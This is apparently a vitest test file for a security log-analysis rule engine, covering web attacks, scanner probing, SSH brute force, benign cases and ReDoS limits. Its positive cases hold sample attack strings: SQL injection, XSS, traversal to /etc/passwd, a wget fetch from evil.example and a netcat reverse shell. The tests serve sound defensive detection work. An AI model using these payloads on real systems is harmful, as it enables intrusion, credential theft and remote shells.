import { describe, it, expect } from 'vitest';
import { analyzeLogs } from '../index';
import { parseLogs } from '../parser';
import { buildIpContext, evaluateRules } from '../ruleEngine';
import { apache, ssh, UA } from './helpers';

function rule(text: string, idx = 0) {
  const logs = parseLogs(text, 2024);
  return evaluateRules(logs[idx], buildIpContext(logs));
}
const web = (path: string, ua?: string) => rule(apache('9.9.9.9', path, { ua }));

describe('rule engine - web positives', () => {
  const cases: [string, string][] = [
    ["/products?id=1' UNION SELECT username,password FROM users--", 'SQL Injection'],
    ['/p?id=1%20union%20all%20select%20null,null', 'SQL Injection'],
    ["/login?u=admin' or '1'='1", 'SQL Injection'],
    ['/p?id=1+AND+SLEEP(5)', 'SQL Injection'],
    ['/p?id=1;DROP TABLE users', 'SQL Injection'],
    ['/p?q=1%2527%2520or%25201%253D1', 'SQL Injection'],
    ['/p?x=select+table_name+from+information_schema.tables', 'SQL Injection'],
    ['/search?q=<script>alert(1)</script>', 'Cross-Site Scripting'],
    ['/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E', 'Cross-Site Scripting'],
    ['/x?u=javascript:alert(document.cookie)', 'Cross-Site Scripting'],
    ['/x?n=<img src=x onerror=alert(1)>', 'Cross-Site Scripting'],
    ['/x?n=<svg/onload=alert(1)>', 'Cross-Site Scripting'],
    ['/download?file=../../../etc/passwd', 'Path Traversal'],
    ['/download?file=..%2f..%2f..%2fetc%2fpasswd', 'Path Traversal'],
    ['/download?file=%2e%2e%2f%2e%2e%2fwin.ini', 'Path Traversal'],
    ['/download?file=%252e%252e%252fboot.ini', 'Path Traversal'],
    ['/ping?host=1.1.1.1;cat /etc/hosts', 'Command Injection'],
    ['/ping?host=1.1.1.1|id', 'Command Injection'],
    ['/ping?host=$(whoami)', 'Command Injection'],
    ['/ping?host=`id`', 'Command Injection'],
    ['/ping?host=x&&wget http://evil.example/a.sh', 'Command Injection'],
    ['/ping?host=x;nc -e /bin/sh 10.0.0.1 4444', 'Command Injection'],
  ];
  it.each(cases)('%s -> %s', (path, cat) => {
    const r = web(path);
    expect(r.category).toBe(cat);
    expect(r.confidence).toBeGreaterThanOrEqual(70);
    expect(r.matches[0].ruleId).toMatch(/^[A-Z]+-\d{3}$/);
  });
  it.each(['sqlmap/1.7', 'Nikto/2.1.6', 'Nmap Scripting Engine', 'gobuster/3.5', 'masscan/1.3', 'WPScan v3', 'zgrab/0.x', 'dirb 2.22'])('scanner UA %s', (ua) => {
    expect(web('/', ua).category).toBe('Vulnerability Scanner');
  });
  it('flags scanner probing bursts without scanner UA', () => {
    const paths = ['/.env', '/.git/config', '/wp-login.php', '/admin', '/phpmyadmin/', '/.aws/credentials', '/backup.zip'];
    const text = paths.map((p) => apache('7.7.7.7', p, { status: 404 })).join('\n');
    expect(rule(text, 2).category).toBe('Vulnerability Scanner');
  });
});

describe('rule engine - benign negatives', () => {
  const benign = [
    '/search?q=select+a+seat+for+the+show',
    '/search?q=union+station+parking',
    '/search?q=SELECT+committee',
    '/users?name=O%27Brien',
    "/users?name=O'Brien&city=Dublin",
    '/search?q=drop+shipping+tips',
    '/blog/how-to-script-your-life',
    '/search?q=javascript+tutorial',
    '/search?q=javascript:+the+good+parts',
    '/assets/app.min.js?v=1.2.3',
    '/api/v1/items?id=42&sort=name&order=asc',
    '/products?category=shoes&page=2;',
    '/search?q=cat+id+card',
    '/wp-content/uploads/2023/10/photo.jpg',
    '/api/status;jsessionid=ABC123',
  ];
  it.each(benign)('%s is clean', (p) => {
    const r = web(p);
    expect(r.matches).toEqual([]);
    expect(r.category).toBe('Benign');
  });
  it.each([UA, 'curl/8.4.0', 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)', 'kube-probe/1.28'])('UA %s is clean', (ua) => {
    expect(web('/healthz', ua).matches).toEqual([]);
  });
  it('a few 404s are not a scanner', () => {
    const text = ['/favicon.ico', '/old-page', '/admin', '/robots.txt'].map((p) => apache('5.5.5.5', p, { status: 404 })).join('\n');
    expect(rule(text, 2).category).toBe('Benign');
  });
});

describe('rule engine - ssh aggregation', () => {
  const fail = (s: number, user: string, ip = '6.6.6.6') => ssh(`Mar  5 10:00:${String(s).padStart(2, '0')}`, `Failed password for ${user} from ${ip} port 22 ssh2`);
  it('brute force: 5 failures within 60s', () => {
    const t = [0, 5, 10, 15, 20].map((s) => fail(s, 'root')).join('\n');
    expect(rule(t, 0).category).toBe('Brute Force');
  });
  it('brute force: 10 failures spread over hours', () => {
    const t = Array.from({ length: 10 }, (_, i) => ssh(`Mar  5 ${String(i + 1).padStart(2, '0')}:00:00`, 'Failed password for root from 6.6.6.6 port 22 ssh2')).join('\n');
    expect(rule(t, 3).category).toBe('Brute Force');
  });
  it('does not flag 10 scattered typos from a NAT with many good logins', () => {
    const hh = (i: number) => String(i + 1).padStart(2, '0');
    const t = Array.from({ length: 10 }, (_, i) => ssh(`Mar  5 ${hh(i)}:00:00`, 'Failed password for alice from 8.8.8.8 port 22 ssh2'))
      .concat(Array.from({ length: 6 }, (_, i) => ssh(`Mar  5 ${hh(i)}:05:00`, 'Accepted publickey for alice from 8.8.8.8 port 22 ssh2'))).join('\n');
    expect(rule(t, 0).category).toBe('Benign');
  });
  it('does not flag 3 mistyped passwords', () => {
    const t = [0, 20, 40].map((s) => fail(s, 'alice', '8.8.8.8')).join('\n');
    expect(rule(t, 0).category).toBe('Benign');
  });
  it('credential stuffing: >=4 distinct usernames', () => {
    const t = ['root', 'admin', 'test', 'oracle'].map((u, i) => fail(i * 10, u)).join('\n');
    expect(rule(t, 0).category).toBe('Credential Stuffing');
  });
  it('accepted login after brute force is Critical', () => {
    const t = [0, 5, 10, 15, 20, 25].map((s) => fail(s, 'root')).concat(ssh('Mar  5 10:01:00', 'Accepted password for root from 6.6.6.6 port 22 ssh2')).join('\n');
    const r = rule(t, 6);
    expect(r.confidence).toBeGreaterThanOrEqual(95);
    expect(r.matches.some((m) => m.ruleId === 'SSH-003')).toBe(true);
  });
  it('normal accepted login is clean', () => {
    expect(rule(ssh('Mar  5 10:01:00', 'Accepted publickey for dev from 8.8.8.8 port 22 ssh2')).category).toBe('Benign');
  });
});

describe('ReDoS and size bounds', () => {
  const run = (path: string) => {
    const t0 = performance.now();
    const r = analyzeLogs(apache('1.2.3.4', path));
    return { ms: performance.now() - t0, r };
  };
  it('union + /**/ x60 finishes fast', () => {
    expect(run('/p?q=union' + '/**/'.repeat(60) + 'x').ms).toBeLessThan(100);
  });
  it('union/* x2000 without closer finishes fast', () => {
    expect(run('/p?q=' + 'union/*'.repeat(2000)).ms).toBeLessThan(100);
  });
  it('still detects union/**/select and commented padding', () => {
    expect(run('/p?q=1 union/**/select 1').r.events[0].rule.matches.map((m) => m.ruleId)).toContain('SQLI-001');
    expect(run('/p?q=1 union/* a ** b */all/**/select 1').r.events[0].rule.matches.map((m) => m.ruleId)).toContain('SQLI-001');
  });
  it('truncates over-long lines and says why a cut line was skipped', () => {
    const r = analyzeLogs(apache('1.2.3.4', '/' + 'a'.repeat(20000)));
    expect(r.events).toEqual([]);
    expect(r.importReport).toMatchObject({ truncatedLines: 1, skipped: 1 });
    expect(r.importReport!.skippedPreview[0].reason).toBe('Longer than 8,000 characters and not recognised after being cut');
  });
});
